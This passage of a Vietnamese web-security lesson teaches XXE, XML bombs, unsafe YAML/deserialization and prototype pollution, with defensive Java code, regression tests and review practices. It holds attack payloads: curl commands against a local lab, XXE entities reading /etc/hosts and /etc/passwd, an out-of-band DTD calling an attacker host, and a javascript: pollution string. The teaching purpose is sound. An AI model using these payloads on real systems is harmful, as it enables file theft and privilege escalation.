      <td><code>200</code> — và âm thầm làm bẩn <code>Object.prototype</code> khi nhận <code>{"__proto__":{"isAdmin":true}}</code></td>
    </tr>
    <tr>
      <td><code>POST /reset-prototype</code></td>
      <td>Xoá <code>Object.prototype.isAdmin</code> và <code>.role</code> để dọn sạch giữa các lượt thử</td>
      <td><code>200</code> (<code>{"reset": true}</code>); đưa <code>/api/admin-check</code> trở về <code>403</code></td>
    </tr>
    <tr>
      <td><code>POST /safe/import-xml</code></td>
      <td>Đọc XML body qua hàm đồ chơi <code>parseXmlSafe()</code> (cấm DTD/ENTITY)</td>
      <td><code>400</code> (<code>ERR_XML_DTD_FORBIDDEN</code>) với XXE/Bomb; <code>200</code> với XML sạch</td>
    </tr>
    <tr>
      <td><code>POST /vuln/import-xml</code></td>
      <td>Đọc XML body qua parser mô phỏng có lỗ <code>parseXmlUnsafe()</code></td>
      <td><code>200</code> trả về kết quả mô phỏng XXE hoặc XML Bomb</td>
    </tr>
  </tbody>
</table>

<p>Mở Terminal 1 để bật server, rồi ở Terminal 2 chạy lần lượt các bước 1–4 bên dưới để thấy tận mắt <code>GET /api/admin-check</code> lật từ <code>403</code> sang <code>200 GRANTED_ADMIN</code> khi đánh vào <code>/vuln/profile-prefs</code> — và đứng vững ở <code>403</code> trên <code>/safe/profile-prefs</code> <em>(đã kiểm chứng thực tế trên <code>127.0.0.1:18563</code>; các lệnh dưới đây dành cho bạn tự gõ tương tác trên laptop, không chụp vào khối <code>.out</code>)</em>:</p>

<pre><code class="language-bash"><span class="tok-comment"># Terminal 1: bật server lab cục bộ (bấm Ctrl+C để tắt khi học xong)</span>
node chay/sec-6-3-xml-deser/05-lab-http-cuc-bo.mjs

<span class="tok-comment"># Terminal 2: 1) Kiểm tra cổng admin trước khi tấn công -&gt; 403 DENIED</span>
curl -s http://127.0.0.1:18563/api/admin-check

<span class="tok-comment"># 2) Gửi payload Prototype Pollution vào /safe -&gt; BỊ CHẶN (400), cổng admin vẫn 403</span>
curl -s -X POST http://127.0.0.1:18563/safe/profile-prefs -H "Content-Type: application/json" -d '{"__proto__":{"isAdmin":true}}'
curl -s http://127.0.0.1:18563/api/admin-check

<span class="tok-comment"># 3) Gửi CÙNG payload vào /vuln -&gt; làm bẩn Object.prototype -&gt; cổng admin lật thành 200 GRANTED_ADMIN!</span>
curl -s -X POST http://127.0.0.1:18563/vuln/profile-prefs -H "Content-Type: application/json" -d '{"__proto__":{"isAdmin":true}}'
curl -s http://127.0.0.1:18563/api/admin-check

<span class="tok-comment"># 4) Dọn sạch Object.prototype và thử bắn XXE vào /safe/import-xml -&gt; BỊ CHẶN (400)</span>
curl -s -X POST http://127.0.0.1:18563/reset-prototype
curl -s -X POST http://127.0.0.1:18563/safe/import-xml -H "Content-Type: application/xml" -d '&lt;!DOCTYPE x [&lt;!ENTITY s SYSTEM "file:///etc/hosts"&gt;]&gt;&lt;booking&gt;&lt;room&gt;B301&lt;/room&gt;&lt;owner&gt;&amp;s;&lt;/owner&gt;&lt;/booking&gt;'</code></pre>

<p><strong>C. Bên Spring Boot (Java):</strong> các hệ thống backend Java trong doanh nghiệp là mục tiêu hàng đầu của XXE, SnakeYAML và giải tuần tự hoá nhị phân vì hay tích hợp XML/SOAP/hoá đơn điện tử và mang nhiều thư viện lớn trên classpath. Đây là bốn mẫu phòng thủ chuẩn mà lập trình viên Spring Boot nào cũng cần nằm lòng <em>(đoạn mã Java minh hoạ — không chạy trong bài)</em>.</p>
<p><em>Giải thích nhanh cú pháp Java dùng bên dưới:</em> trong API XML DOM của Java, <code>dbf.setFeature(uri, boolean)</code> bật hoặc tắt các tính năng lõi của bộ phân tích trước khi tạo parser; còn <code>ObjectInputFilter.Config.createFilter("com.labflow.dto.*;!*")</code> là bộ lọc danh sách trắng có từ Java 9+, nghĩa là "chỉ cho phép giải tuần tự các class nằm trong gói <code>com.labflow.dto</code>, từ chối mọi thứ còn lại (<code>!*</code>)".</p>

<pre><code class="language-java"><span class="tok-comment">// Mẫu phòng thủ phân tích cú pháp trên Spring Boot / Java (minh hoạ — không chạy trong bài)</span>
import javax.xml.parsers.DocumentBuilderFactory;
import org.yaml.snakeyaml.LoaderOptions;
import org.yaml.snakeyaml.Yaml;
import org.yaml.snakeyaml.constructor.SafeConstructor;
import com.fasterxml.jackson.databind.ObjectMapper;
import java.io.ObjectInputFilter;

public class SafeParsingExamples {

  <span class="tok-comment">// 1. Chặn XXE chuẩn OWASP cho Java DOM DocumentBuilderFactory</span>
  public static DocumentBuilderFactory safeXmlFactory() throws Exception {
    DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
    <span class="tok-comment">// Phòng tuyến chính: cấm hoàn toàn mọi khai báo DOCTYPE</span>
    dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
    <span class="tok-comment">// Phòng thủ nhiều lớp phòng trường hợp parser cũ bỏ qua cờ trên:</span>
    dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
    dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
    dbf.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
    dbf.setXIncludeAware(false);
    dbf.setExpandEntityReferences(false);
    return dbf;
  }

  <span class="tok-comment">// 2. YAML an toàn trên Spring Boot / SnakeYAML (chặn CVE-2022-1471)</span>
  public static Object parseSafeYaml(String rawYaml) {
    LoaderOptions options = new LoaderOptions();
    options.setMaxAliasesForCollections(20); <span class="tok-comment">// Giảm rủi ro bom bí danh YAML</span>
    options.setNestingDepthLimit(10);
    Yaml yaml = new Yaml(new SafeConstructor(options));
    return yaml.load(rawYaml);
  }

  <span class="tok-comment">// 3. Jackson JSON an toàn: TUYỆT ĐỐI KHÔNG gọi mapper.enableDefaultTyping() với dữ liệu ngoài!</span>
  public static ObjectMapper safeObjectMapper() {
    <span class="tok-comment">// ObjectMapper mặc định của Spring Boot ánh xạ vào DTO cố định rất an toàn.</span>
    return new ObjectMapper();
  }

  <span class="tok-comment">// 4. Nếu mã cũ bắt buộc dùng ObjectInputStream, gắn bộ lọc danh sách trắng Java 9+ ObjectInputFilter</span>
  public static ObjectInputFilter legacyDeserFilter() {
    return ObjectInputFilter.Config.createFilter("com.labflow.dto.BookingDto;!*");
  }
}</code></pre>

<h3>6. Góc kẻ xấu: những sự cố thật, biến thể nâng cao, cách phát hiện và bản đồ Chương 6</h3>
<p>Phân tích cú pháp nguy hiểm không phải chuyện lý thuyết trong giáo trình — nó là nguyên nhân của hàng loạt lỗ hổng nghiêm trọng nhất lịch sử web:</p>
<ul>
  <li><strong>Apache POI OOXML XXE (2014 — <code>CVE-2014-3529</code>, nguồn NVD):</strong> Apache POI là thư viện Java tiêu chuẩn dùng để đọc tệp Microsoft Office (<code>.xlsx</code>, <code>.docx</code>, <code>.pptx</code>). Các phiên bản trước 3.10.1 để bật giải thực thể ngoài XML khi đọc các tệp XML đóng gói bên trong tệp nén Office. Rất nhiều ứng dụng không hề mở API XML — chỉ có đúng nút "Tải lên bảng Excel" — bỗng nhiên dính XXE đọc tệp máy chủ và SSRF!</li>
  <li><strong>Apache Struts 2 REST Plugin XStream Deserialisation (2017 — <code>CVE-2017-9805</code>, nguồn Apache / NVD):</strong> Plugin REST của Struts 2 dùng thư viện XStream để giải tuần tự hoá thân request XML thành đối tượng Java mà không giới hạn danh sách class cho phép. Kẻ tấn công chỉ cần gửi một payload XML chứa chuỗi gadget Java để chạy mã từ xa (RCE) không cần đăng nhập trên hàng loạt máy chủ doanh nghiệp chưa kịp vá.</li>
  <li><strong>Lodash <code>defaultsDeep</code> (2019 — <code>CVE-2019-10744</code>, nguồn NVD / Snyk) &amp; Elastic Kibana Timelion (2019 — <code>CVE-2019-7609</code>, nguồn NVD):</strong> Ở <code>CVE-2019-10744</code>, hàm <code>defaultsDeep</code> của Lodash (trước bản <code>4.17.12</code>) đi theo <code>constructor.prototype</code> và làm bẩn <code>Object.prototype</code> (đã sửa ở bản <code>4.17.12</code>) — cùng kiểu đường đi <code>constructor.prototype</code> bạn vừa chạy lại ở Demo 3! Cùng năm đó, <code>CVE-2019-7609</code> chứng minh Prototype Pollution không hề vô hại: kẻ xấu làm ô nhiễm <code>Object.prototype</code> (nhắm vào <code>env</code>/<code>shell</code>) trong tính năng Timelion của Kibana rồi nối sang gadget <code>child_process</code> của Node.js (<code>options.shell</code> và <code>options.env</code> chứa <code>NODE_OPTIONS</code>) để chiếm quyền chạy mã từ xa (RCE) trên máy chủ.</li>
  <li><strong>SnakeYAML khởi tạo constructor tuỳ ý (2022 — <code>CVE-2022-1471</code>, nguồn NVD):</strong> Bộ <code>Constructor</code> mặc định của SnakeYAML 1.x cho phép tài liệu YAML lạ gọi hàm tạo của bất kỳ class Java nào qua thẻ (như <code>!!javax.script.ScriptEngineManager</code>). Sau công bố này, cộng đồng Java và Spring đồng loạt chuyển sang dùng <code>SafeConstructor</code> và nâng cấp lên SnakeYAML 2.x.</li>
</ul>

<p><strong>Ba biến thể nâng cao mà kỹ sư senior và phỏng vấn viên rất thích hỏi:</strong></p>
<ul>
  <li><strong>Blind / Out-of-Band (OOB) XXE (XXE mù / tuồn dữ liệu kênh ngoài):</strong> Nếu server chỉ đọc XML chứ không in bất kỳ trường nào ra phản hồi HTTP thì sao? Kẻ tấn công dùng <em>Thực thể tham số XML</em> (Parameter Entities dạng <code>&lt;!ENTITY % dtd SYSTEM "http://attacker/evil.dtd"&gt; %dtd;</code>) ra lệnh cho parser đọc tệp cục bộ rồi ghép nội dung vào một yêu cầu HTTP/DNS gửi thẳng về máy chủ của kẻ tấn công — cùng nguyên lý tuồn kênh ngoài với Blind SSRF ở <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1</a>. Tắt hẳn DTD sẽ chặn sạch luôn cả Blind XXE!</li>
  <li><strong>Prototype Pollution phía trình duyệt (Client-Side) → DOM XSS:</strong> Prototype Pollution không chỉ nằm ở backend Node.js. Nếu JavaScript ở frontend phân tích <code>location.search</code> (ví dụ <code>?__proto__[transport_url]=javascript:alert(1)</code>) bằng bộ đọc query có lỗ, nó sẽ làm ô nhiễm <code>Object.prototype</code> ngay trên trình duyệt nạn nhân và kích hoạt gadget thành DOM XSS (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>).</li>
  <li><strong>Gadget leo thang Prototype Pollution phía server (RCE, mã trạng thái, CORS, ORM):</strong> Khi <code>Object.prototype</code> trên máy chủ Node.js bị ô nhiễm, kẻ tấn công săn các gadget trong Express, bộ biên dịch template EJS/Pug (<code>outputFunctionName</code>), <code>child_process.spawn</code>/<code>fork</code> (<code>options.shell</code> và <code>options.env</code> chứa <code>NODE_OPTIONS</code>), hay thậm chí tuỳ chọn định dạng JSON/header lỗi (<code>status</code>, <code>exposedHeaders</code>) để từ một thuộc tính thừa leo lên chiếm toàn bộ server — hoặc phát hiện Blind Server-Side Prototype Pollution bằng cách quan sát dấu hiệu thay đổi nhỏ ở phản hồi (như thụt lề JSON hay mã trạng thái HTTP đổi bất thường).</li>
</ul>

<p><strong>Quy trình 4 bước phát hiện và kiểm thử lỗi phân tích nguy hiểm trong codebase của bạn:</strong></p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Quét các điểm gọi parser (sink)</span><span class="lz-d">Dùng <code>grep</code> tìm trong mã nguồn mọi chỗ gọi bộ phân tích XML (<code>DocumentBuilderFactory</code>, <code>XMLInputFactory</code>, <code>libxmljs</code>, <code>fast-xml-parser</code>), <code>yaml.load</code>, <code>ObjectInputStream</code>, <code>enableDefaultTyping</code>, và các hàm tự viết <code>deepMerge</code> / <code>setByPath</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Thử thủ công trên lab cục bộ</span><span class="lz-d">Bắn thử một khai báo DTD vô hại vào endpoint nhận XML/SVG/DOCX, một thẻ <code>!!</code> vào endpoint YAML, và cả hai payload <code>__proto__</code> lẫn <code>constructor.prototype</code> vào API JSON/query trên <code>127.0.0.1</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Chạy SAST &amp; kiểm thư viện phụ thuộc</span><span class="lz-d">Bật bộ luật Semgrep / CodeQL cho XXE, giải tuần tự hoá và Prototype Pollution (ta sẽ thực hành cấu hình máy quét ở <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>), kết hợp <code>npm audit</code> (<a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Bài 8.1</a>) để bắt sớm các thư viện cũ như <code>lodash</code> đời cũ, <code>js-yaml</code> v3 hay SnakeYAML 1.x.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Khoá bằng test hồi quy CI</span><span class="lz-d">Thêm bộ test tự động (Demo 4 bên dưới) chứng minh DTD, thẻ YAML tự tạo, gadget <code>$type</code>, <code>__proto__</code> và <code>constructor.prototype</code> đều bị từ chối mặc định (fail closed).</span></div>
</div>

<p><strong>Vị trí của Bài 6.3 trên bản đồ Chương 6:</strong></p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">6.1</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">SSRF: khi server đi lấy dữ liệu hộ kẻ tấn công</a></div><div class="lz-nsub">Gọi HTTP trực tiếp từ backend vào Cloud Metadata <code>169.254.169.254</code> và dịch vụ mạng nội bộ.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.2</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Tải file lên an toàn</a></div><div class="lz-nsub">Kiểm tra kiểu tệp thật, giới hạn dung lượng và lưu lên R2/S3 an toàn (nơi tệp SVG/DOCX/XLSX có thể cõng payload XML).</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.3</span><div class="lz-nbody"><div class="lz-ntitle">Phân tích nguy hiểm: XML, YAML, deserialize (Bạn đang ở đây)</div><div class="lz-nsub">XXE, XML Bomb, thẻ YAML nguy hiểm, giải tuần tự hoá không an toàn và Prototype Pollution trên JavaScript.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.4</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Tự gây từ chối dịch vụ trong code của mình</a></div><div class="lz-nsub">ReDoS do regex quay lui, payload JSON/multipart khổng lồ và các giới hạn tài nguyên giữ cho app không bị đánh sập.</div></div></div>
</div>

<h3>7. Khoá chặt bằng bộ test hồi quy tự động</h3>
<p>Một bản vá bảo mật chỉ nhớ trong đầu rất dễ bị phá hỏng sau sáu tháng khi đồng đội đổi thư viện XML hoặc tự viết thêm hàm gộp cài đặt mới. Hãy khoá chặt mọi phòng tuyến trong bài bằng bộ test <code>node:test</code> tự động (<code>chay/sec-6-3-xml-deser/04-test-hoi-quy-parsing.mjs</code>) chạy chỉ vài chục mili-giây trên mỗi pull request:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Chạy trên máy bạn: node --test chay/sec-6-3-xml-deser/04-test-hoi-quy-parsing.mjs</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import { parseXmlSafe } from './01-xxe-va-xml-bomb-demo.mjs';
import { parseSafeYamlConfig, deserializeSafeUserPreference } from './02-yaml-va-deser-nguy-hiem.mjs';
import { safeDeepMerge } from './03-prototype-pollution-va-va-loi.mjs';

test('2. parseXmlSafe blocks XXE file:// local file read', () =&gt; {
  const xxe = '&lt;!DOCTYPE x [&lt;!ENTITY s SYSTEM "file:///etc/passwd"&gt;]&gt;&lt;booking&gt;&lt;room&gt;B301&lt;/room&gt;&lt;owner&gt;&amp;s;&lt;/owner&gt;&lt;/booking&gt;';
  assert.throws(() =&gt; parseXmlSafe(xxe), /ERR_XML_DTD_FORBIDDEN/);
});

test('5. parseSafeYamlConfig blocks !!js/function executable YAML tag', () =&gt; {
  const evilYaml = 'theme: dark&#92;nhook: !!js/function "(() =&gt; 1)()"';
  assert.throws(() =&gt; parseSafeYamlConfig(evilYaml), /ERR_UNSAFE_YAML_TAG/);
});

test('8. safeDeepMerge blocks constructor.prototype bypass (CVE-2019-10744 pattern)', () =&gt; {
  const target = Object.create(null);
  assert.throws(
    () =&gt; safeDeepMerge(target, JSON.parse('{"constructor":{"prototype":{"role":"admin"}}}')),
    /ERR_PROTOTYPE_POLLUTION_BLOCKED/
  );
  assert.equal(({}).role, undefined);
});</code></pre>

<div class="out">✔ 1. parseXmlSafe accepts valid XML with standard entities (1.178083ms)
✔ 2. parseXmlSafe blocks XXE file:// local file read (0.216375ms)
✔ 3. parseXmlSafe blocks XXE SSRF to Cloud Metadata 169.254.169.254 (0.065625ms)
✔ 4. parseXmlSafe blocks XML Bomb (Billion Laughs) entity expansion (0.061125ms)
✔ 5. parseSafeYamlConfig blocks !!js/function executable YAML tag (0.156208ms)
✔ 6. deserializeSafeUserPreference blocks polymorphic $type gadget &amp; verifies HMAC (0.429209ms)
✔ 7. safeDeepMerge blocks __proto__ pollution and leaves Object.prototype clean (0.10675ms)
✔ 8. safeDeepMerge blocks constructor.prototype bypass (CVE-2019-10744 pattern) (0.06275ms)
ℹ tests 8
ℹ suites 0
ℹ pass 8
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 64.942958</div>

<p>Tám test xanh rờn, không cài một gói ngoài nào, chạy chưa tới 70 mili-giây — phủ trọn XXE đọc tệp, XXE SSRF, bom XML, thẻ YAML độc, gadget giải tuần tự hoá đa hình, sửa lén token HMAC, <code>__proto__</code> và <code>constructor.prototype</code>.</p>

<h3>8. Ở công ty làm thế nào</h3>
<p>Khi đi thực tập OJT hoặc làm chính thức ở các đội backend (Node.js lẫn Spring Boot), các kỹ sư duyệt code (PR review) thường áp đúng 6 thói quen thực chiến sau:</p>
<ol>
  <li><strong>Ưu tiên JSON thuần dữ liệu thay cho XML, YAML hay luồng nhị phân</strong> bất cứ khi nào đội mình tự thiết kế giao diện API. Nếu ngân hàng hay đối tác cũ bắt buộc dùng XML, gói một factory tạo parser đã tăng cứng vào đúng một module dùng chung để không ai vô tình gọi <code>DocumentBuilderFactory.newInstance()</code> trần.</li>
  <li><strong>Luôn để mắt tới "XML ẩn" trong tệp tải lên:</strong> mọi dịch vụ đọc <code>.svg</code>, <code>.docx</code>, <code>.xlsx</code>, <code>.pptx</code> hoặc <code>.pdf</code>/XFA phải giữ thư viện phân tích luôn cập nhật và tắt DTD — tốt hơn nữa là chạy khâu chuyển đổi tài liệu nặng trong container cô lập, không có quyền chạm Cloud Metadata hay mật khẩu CSDL.</li>
  <li><strong>Cấm giải tuần tự hoá định dạng thực thi từ bên ngoài:</strong> cấm <code>ObjectInputStream</code> cho dữ liệu ngoài, cấm Jackson <code>enableDefaultTyping()</code>, cấm <code>yaml.load()</code> không kèm lược đồ an toàn, và cấm <code>eval()</code> / <code>new Function()</code> trên bất kỳ chuỗi nào có nguồn từ mạng.</li>
  <li><strong>Kiểm lược đồ trước (schema-first) trên Node.js bằng Zod / Ajv / Valibot:</strong> xác thực <code>req.body</code> và <code>req.query</code> ra đúng tập trường DTO trong danh sách trắng thay vì đem gộp sâu thẳng vào object cấu hình hay model.</li>
  <li><strong>Dùng <code>Map</code> hoặc <code>Object.create(null)</code> cho từ điển động</strong> (như bảng tra cứu hay cache có khoá do người dùng đặt) để khoá như <code>"constructor"</code> hay <code>"toString"</code> không bao giờ va chạm với <code>Object.prototype</code>.</li>
  <li><strong>Tự động hoá quét thư viện và mã tĩnh (SAST) trong CI:</strong> chạy <code>npm audit</code> / OWASP Dependency-Check và luật Semgrep trên mỗi PR để một thư viện lỗi thời không thể âm thầm mở lại cửa XXE, SnakeYAML RCE hay Lodash Prototype Pollution (xem thêm <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a>).</li>
</ol>

<p><strong>Bảng đối chiếu: cách vá CHƯA ĐỦ mà nhiều người tưởng đủ — so với cách làm ĐÚNG chuẩn production:</strong></p>
<table>
  <thead>
    <tr>
      <th>Cách làm chưa đủ (VẪN HỞ!)</th>
      <th>Vì sao kẻ tấn công vẫn vượt qua được</th>
      <th>Cách làm đúng chuẩn production</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Dùng regex xoá chữ <code>file://</code> hoặc <code>/etc/passwd</code> trước khi parse XML</td>
      <td>Bị vượt qua bởi <code>http://</code> SSRF, thực thể tham số (<code>%dtd;</code>), mã hoá UTF-16, và bom XML Billion Laughs (chẳng dùng URI nào)</td>
      <td>Tắt hẳn DTD/thực thể ngoài trên các parser XML đầy đủ (<code>disallow-doctype-decl=true</code> trên Java; <code>noent: false</code>/<code>dtdload: false</code> trên <code>libxmljs</code>; <code>defusedxml</code> trên Python). Với <code>fast-xml-parser</code> (vốn không nạp thực thể ngoài), đặt <code>processEntities: false</code> để tránh bom thực thể và giữ thư viện luôn mới</td>
    </tr>
    <tr>
      <td>"App mình không có API XML, chỉ có upload Excel/SVG"</td>
      <td><code>.svg</code> CHÍNH LÀ XML; <code>.docx</code>/<code>.xlsx</code> là tệp ZIP chứa đầy XML được thư viện như Apache POI hay ImageMagick phân tích</td>
      <td>Cập nhật thư viện đọc tài liệu/ảnh, tắt DTD trong parser XML bên dưới, và hạ SVG/XML tải lên xuống <code>application/octet-stream</code> khi lưu trữ</td>
    </tr>
    <tr>
      <td>Gọi <code>new Yaml().load(input)</code> (SnakeYAML 1.x) hoặc <code>yaml.load()</code> (<code>js-yaml</code> v3 / PyYAML)</td>
      <td>Cho phép khởi tạo class hoặc hàm tuỳ ý qua thẻ YAML (<code>!!javax...</code>, <code>!!js/function</code>)</td>
      <td>Dùng <code>SafeConstructor</code> + <code>LoaderOptions</code> trên SnakeYAML 2.x (Spring Boot 3.1+), <code>js-yaml</code> v4 với <code>JSON_SCHEMA</code>, Python <code>yaml.safe_load()</code>, kèm giới hạn alias/độ sâu</td>
    </tr>
    <tr>
      <td>Mã hoá Base64 đối tượng tuần tự hoá rồi nhét vào cookie hoặc input ẩn</td>
      <td>Base64 giải mã, sửa nội dung rồi mã hoá lại chỉ mất vài giây — không hề chống giả mạo</td>
      <td>Cất trạng thái trên server (Redis/CSDL) hoặc dùng JSON thuần kèm chữ ký HMAC-SHA256 kiểm bằng <code>timingSafeEqual</code></td>
    </tr>
    <tr>
      <td>Nghĩ dùng <code>JSON.parse()</code> là miễn nhiễm với Prototype Pollution</td>
      <td><code>JSON.parse()</code> vẫn giữ <code>"__proto__"</code> là khoá riêng; đưa object đó vào hàm <code>deepMerge()</code> viết ẩu vẫn làm bẩn <code>Object.prototype</code></td>
      <td>Kiểm chặt bằng lược đồ Zod/Ajv, không gộp sâu <code>req.body</code> thô, và chặn cả ba khoá <code>__proto__</code>, <code>constructor</code>, <code>prototype</code></td>
    </tr>
    <tr>
      <td>Chỉ kiểm <code>if (key === '__proto__') continue;</code> trong hàm merge</td>
      <td>Bị vượt qua ngay bằng <code>{"constructor":{"prototype":{"role":"admin"}}}</code> (cùng đường đi <code>constructor.prototype</code> trong Lodash <code>CVE-2019-10744</code>)</td>
      <td>Chặn cả ba khoá (<code>__proto__</code>, <code>constructor</code>, <code>prototype</code>), kiểm <code>Object.hasOwn()</code>, và dựng đích bằng <code>Object.create(null)</code> hoặc <code>Map</code></td>
    </tr>
    <tr>
      <td>Chỉ dựa duy nhất vào <code>Object.freeze(Object.prototype)</code></td>
      <td>Có thể làm vỡ một số gói npm bên thứ ba vốn chỉnh prototype hợp lệ, và không chặn được việc làm bẩn prototype của các class tự tạo</td>
      <td>Vá tận gốc tại lớp merge/schema trước; có thể test kỹ rồi bật thêm cờ Node.js <code>--disable-proto=throw</code> làm lớp phòng thủ sâu</td>
    </tr>
    <tr>
      <td>Bật Jackson <code>enableDefaultTyping()</code> trên Spring Boot cho tiện parse JSON đa hình</td>
      <td>Cho phép kẻ tấn công điền tên class gadget bất kỳ vào trường kiểu trong JSON, dẫn thẳng tới RCE</td>
      <td>Dùng DTO cố định bình thường, hoặc dùng <code>@JsonTypeInfo</code> kèm danh sách trắng nghiêm ngặt bằng <code>@JsonSubTypes</code></td>
    </tr>
  </tbody>
</table>

<h3>9. Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>"Backend của em chỉ mở REST API JSON và có tính năng tải lên tệp Excel/SVG — liệu có bị XXE không, và em chặn XXE trên Java hoặc Node.js thế nào?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Có! Tệp <code>.svg</code> bản chất là tài liệu XML, còn <code>.xlsx</code>/<code>.docx</code> là tệp nén ZIP chứa các tệp XML bên trong — nếu thư viện đọc chúng để bật DTD/External Entities (như Apache POI <code>CVE-2014-3529</code>), tải một tệp gài bẫy lên vẫn kích hoạt XXE đọc tệp hoặc SSRF. Cách chặn đúng là cấu hình trực tiếp ở parser — tuyệt đối không dùng regex chặn <code>file://</code>: trên các parser XML đầy đủ như <code>DocumentBuilderFactory</code> của Java thì đặt <code>disallow-doctype-decl=true</code> (kèm tắt thực thể ngoài); trên <code>libxmljs</code> giữ <code>noent: false</code>/<code>dtdload: false</code>; còn với <code>fast-xml-parser</code> (vốn không nạp thực thể ngoài) thì đặt <code>processEntities: false</code> để tránh bom thực thể và giữ thư viện luôn mới. Bật thêm IMDSv2 trên cloud làm phòng thủ chiều sâu.</li>
  <li><strong>"Vì sao <code>JSON.parse()</code> an toàn hơn nhiều so với <code>ObjectInputStream</code> của Java hay <code>yaml.load()</code> cũ, nhưng vẫn có thể gián tiếp gây ra lỗi gì?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> <code>JSON.parse()</code> chỉ là bộ phân tích thuần dữ liệu — nó chỉ tạo ra kiểu cơ bản, mảng và object thường, không thể tự khởi tạo class gadget lạ hay chạy hàm thực thi như <code>ObjectInputStream</code> hay thẻ YAML nguy hiểm (CWE-502). Tuy vậy, <code>JSON.parse()</code> vẫn giữ nguyên <code>"__proto__"</code> và <code>"constructor"</code> là các khoá sở hữu bình thường; nếu code phía sau đưa object đó vào hàm <code>deepMerge</code> hoặc hàm gán theo đường dẫn viết ẩu thì vẫn gây ra <strong>Prototype Pollution</strong> (CWE-1321).</li>
  <li><strong>"Giải thích ngắn gọn Prototype Pollution là gì, và vì sao chỉ chặn khoá <code>__proto__</code> trong hàm <code>deepMerge</code> vẫn chưa đủ?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Mọi object JS thường khi không tìm thấy thuộc tính trên chính mình sẽ tra ngược lên bản mẫu chung <code>Object.prototype</code>. Nếu một hàm merge đệ quy thiếu chốt chặn ghi khoá lạ vào <code>target["__proto__"]</code>, nó sửa luôn <code>Object.prototype</code> của cả tiến trình khiến các object không liên quan bỗng kế thừa thuộc tính như <code>isAdmin: true</code>. Chỉ chặn <code>__proto__</code> vẫn hở vì kẻ xấu gửi <code>{"constructor":{"prototype":{"isAdmin":true}}}</code> — đi qua <code>target.constructor</code> (<code>Object</code>) → <code>.prototype</code> (chính là <code>Object.prototype</code>). Cần chặn cả ba khoá <code>__proto__</code>, <code>constructor</code>, <code>prototype</code>, dùng <code>Object.hasOwn()</code>, ưu tiên kiểm lược đồ Zod/Ajv thay vì merge sâu <code>req.body</code>, và dùng <code>Map</code> hoặc <code>Object.create(null)</code>.</li>
  <li><strong>"Prototype Pollution chỉ thêm một thuộc tính vào object thôi, làm sao nó leo thang thành chạy mã từ xa (RCE) trên server Node.js được?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Nhờ các <strong>gadget</strong> trong code ứng dụng, framework hoặc API lõi của Node.js vốn đọc tuỳ chọn không bắt buộc mà quên kiểm <code>Object.hasOwn()</code>. Ví dụ: khi server gọi <code>child_process.spawn(cmd, args, opts)</code> mà không truyền <code>opts.shell</code> hay <code>opts.env</code>, Node.js tra ngược lên <code>Object.prototype</code> bị ô nhiễm và nhận luôn <code>options.shell</code> hoặc <code>options.env</code> (nơi <code>NODE_OPTIONS</code> chỉ có tác dụng khi nằm bên trong <code>env</code> của tiến trình con — đúng chuỗi ô nhiễm <code>env</code>/<code>shell</code> trong Elastic Kibana <code>CVE-2019-7609</code>), hoặc bộ biên dịch template nhặt nhầm tuỳ chọn biên dịch bị đầu độc rồi chạy thẳng mã JS.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
  <li><strong>Chạy lại toàn bộ 4 script cục bộ trên máy bạn</strong> và tự đối chiếu đầu ra: <code>node chay/sec-6-3-xml-deser/01-xxe-va-xml-bomb-demo.mjs</code> và <code>02-yaml-va-deser-nguy-hiem.mjs</code> (mô phỏng cơ chế XXE/XML Bomb và YAML/deserialize + HMAC-SHA256 thật), <code>03-prototype-pollution-va-va-loi.mjs</code> (chạy thật trên V8 cùng cờ <code>--disable-proto=throw</code>), và <code>node --test chay/sec-6-3-xml-deser/04-test-hoi-quy-parsing.mjs</code> (8 test nền xanh sẵn).</li>
